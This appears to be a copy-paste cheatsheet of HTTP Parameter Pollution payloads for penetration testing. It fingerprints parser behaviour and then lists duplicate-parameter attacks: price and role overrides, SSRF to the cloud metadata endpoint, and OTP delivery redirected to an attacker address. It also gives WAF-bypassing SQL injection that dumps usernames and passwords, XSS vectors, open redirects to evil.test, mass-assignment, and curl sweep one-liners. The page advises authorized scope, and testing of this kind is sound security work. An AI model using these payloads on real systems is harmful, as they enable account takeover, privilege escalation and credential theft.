# HPP Payloads & Cheatsheet

Copy-paste library. Replace `‹…›` placeholders and keep overriding/destructive values
scoped to your own test accounts. Fingerprint the stack (`02`) before choosing direction.
Legend: `‹…›` placeholder · `⚑` gotcha · `★` high-signal.

---

## 1. Fingerprinting probes

```
?p=AAAA&p=BBBB                 # first/last/all/array differential (read raw output)  ★
?p[]=A&p[]=B                   # array-shape support?
?p%00x=A                       # PHP param-name null truncation → p=A
?p=A;p=B                       # ';' separator? (Ruby WEBrick, old CGI)
?ID=1&id=2                     # case-collision (ASP/.NET merge vs distinct)
?p=1%26q=2                     # encoded-& : one value here, two after a decode
?p=1&p=2&p=3&...               # many duplicates: last/first/all stable? parser limit?
```
Expected reads: `AAAA`=first (Tomcat/Flask/Go.Get/Perl) · `BBBB`=last (PHP/Django/
Tornado/Rails) · `AAAA,BBBB`=concat (ASP.NET/Node) · both=array (Go `[]`, Zope, PHP `p[]`).

---

## 2. Server-side override (pick order from fingerprint)

```
# last-wins (PHP/Apache, Django, Rails, Tornado) → your copy LAST
item=42&price=100.00&price=0.01
qty=1&qty=-1
role=user&role=admin
userId=me&userId=‹victim›
to=me&to=attacker&amount=10

# first-wins (Tomcat/JSP, Flask, Go .Get, Perl) → your copy FIRST
amount=1&amount=10000
role=admin&role=user
url=http://169.254.169.254/&url=https://allowed.test

# concat (ASP.NET/IIS, Node) → consumer may split on comma; test both elements
role=user&role=admin            # → "user,admin"
```

## 3. Validation-vs-business desync

```
?user=‹you›&user=‹victim›        # validate on you, act on victim (or reverse)
?url=https://allowed.test&url=http://169.254.169.254/latest/meta-data/   # SSRF allow-list vs fetch
?account=me&account=‹victim›     # 2-step: own check step1, act step2
```

## 4. OTP / reset generation-vs-delivery desync ★

```
email=victim@corp.com&email=attacker@evil.test
phone=‹victim›&phone=‹attacker›
username=victim&username=attacker
```
⚑ Test with two addresses you control; observe which account the code validates against
vs where it is delivered.

---

## 5. WAF bypass by splitting

### Concat-join SQLi (ASP.NET/IIS) ★
```
?id=1/**/UNION/*&id=*/SELECT/*&id=*/username,password/*&id=*/FROM/*&id=*/users--
# app → 1/**/UNION/*,*/SELECT/*,*/username,password/*,*/FROM/*,*/users--  → valid SQL
```

### Concat-join XSS (ASP.NET/IIS, Node)
```
?x=<img/src/&x=onerror=alert(1)>
?x=<svg&x=onload=alert(1)>
```

### Occurrence-gap split (payload in the occurrence the APP keeps)
```
# PHP last-wins origin, WAF inspects first:
?q=benign&q=' UNION SELECT NULL,username,password FROM users-- -
# Tomcat first-wins origin, WAF inspects last:
?q=' UNION SELECT ...-- -&q=benign
```

### Query-vs-body (query-only WAF) ★
```
POST /search?q=benign HTTP/1.1
Content-Type: application/x-www-form-urlencoded

q=' OR 1=1-- -
```

### JSON duplicate key (lib keeps last)
```json
{"q":"benign","q":"' OR 1=1-- -"}
{"role":"user","role":"admin"}
```

### Multipart split
```
--X
Content-Disposition: form-data; name="q"

benign
--X
Content-Disposition: form-data; name="q"

' OR 1=1-- -
--X--
```

### Encoded-& / double-encode
```
?a=1%26b=' OR 1=1-- -           # one value until a decode splits it
?a=1%2526b=2                    # double-encode when a mid-path decode happens
```

### PHP name-mangling (dodge name rules)
```
?cmd%00x=id        ? cmd=id        ?c%6dd=id        ?cmd[]=id
```

### Array-shape past a signature
```
?a[]=' OR 1=1-- -        ?a[0]=' OR 1=1-- -        ?a[x]=<svg onload=alert(1)>
```

---

## 6. Injection smuggling (keep #1 benign)

```
# SQLi (last-wins):   ?id=1&id=1 AND (SELECT ...)-- -
# XSS (reflected):    ?name=John&name="><svg onload=alert(1)>
# SSRF:               ?url=https://allowed&url=http://169.254.169.254/latest/meta-data/
# Open redirect:      ?next=/dashboard&next=//evil.test
# Path/matrix:        /report;id=1;id=2     /app;jsessionid=x/admin     /a/..;/admin
```

---

## 7. Client-side HPP (encoded-& into generated URLs) ★

```
?id=4567%26action=delete                 # → <a href="...?id=4567&action=delete">
?lang=en%26next=https://evil.test         # → redirect carries next=
?step=confirm%26to=attacker               # → <form action="...&to=attacker">
#filter=active%26role=admin               # DOM: JS builds /api?filter=active&role=admin
?q=hello%23/admin                         # push into fragment / SPA router
?campaign=x%26coupon=FREE100              # poison a generated share link
```
Detection: inject `%26hpptest=INJECTED`, grep the **raw** response for a decoded
`&hpptest=INJECTED` inside `href`/`src`/`action`/`data`/`Location`.

---

## 8. Array / nesting / mass-assignment

```
?a[]=1&a[]=2                    # force array
?user[role]=admin              # nested key (Rails/Express/PHP)
?user[isAdmin]=true
?order[items][0][price]=0.01
?a[__proto__][x]=1             # prototype pollution attempt (see ../prototype-pollution)
?role=user&role[]=admin        # mixed scalar+array (Spring prefers plain)
```

---

## 9. Cross-transport & infra

```
POST /api?role=user            body: role=admin          # query+body merge precedence
?p=benign&p=PAYLOAD  vs  ?p=PAYLOAD&p=benign              # proxy-vs-origin: find who keeps which
?id=1&id=‹reflected›           # cache-key confusion (unkeyed dup reflected) → ../web-cache
?tenant=public&tenant=internal # LB/rule vs app routing
```

---

## 10. One-liners (authorized scope only)

```bash
# Fingerprint first/last/all across a param on a target you're authorized to test:
curl -s "https://‹target›/path?p=AAAA&p=BBBB" | grep -oE 'AAAA|BBBB|AAAA,BBBB'

# Client-side HPP sweep: inject encoded-& marker, flag decoded reflection in a URL attr:
curl -s "https://‹target›/path?q=x%26hpptest=INJECTED" \
  | grep -oE '(href|src|action|data)="[^"]*hpptest=INJECTED'

# Duplicate every query param with a marker (qsreplace-style) and diff responses:
#   gau ‹target› | uro | grep '=' | while read u; do
#     orig=$(curl -s "$u"); dup=$(curl -s "${u}&$(echo "$u"|grep -oE '[?&][^=]+='|head -1|tr -d '?&=')=ZZMARKER");
#     [ "$orig" != "$dup" ] && echo "DIFF: $u"; done
```
⚑ A response diff / grep hit is a *lead*, not a finding — classify the parser and prove a
consequence manually (`06`). Respect program scope and rate limits.
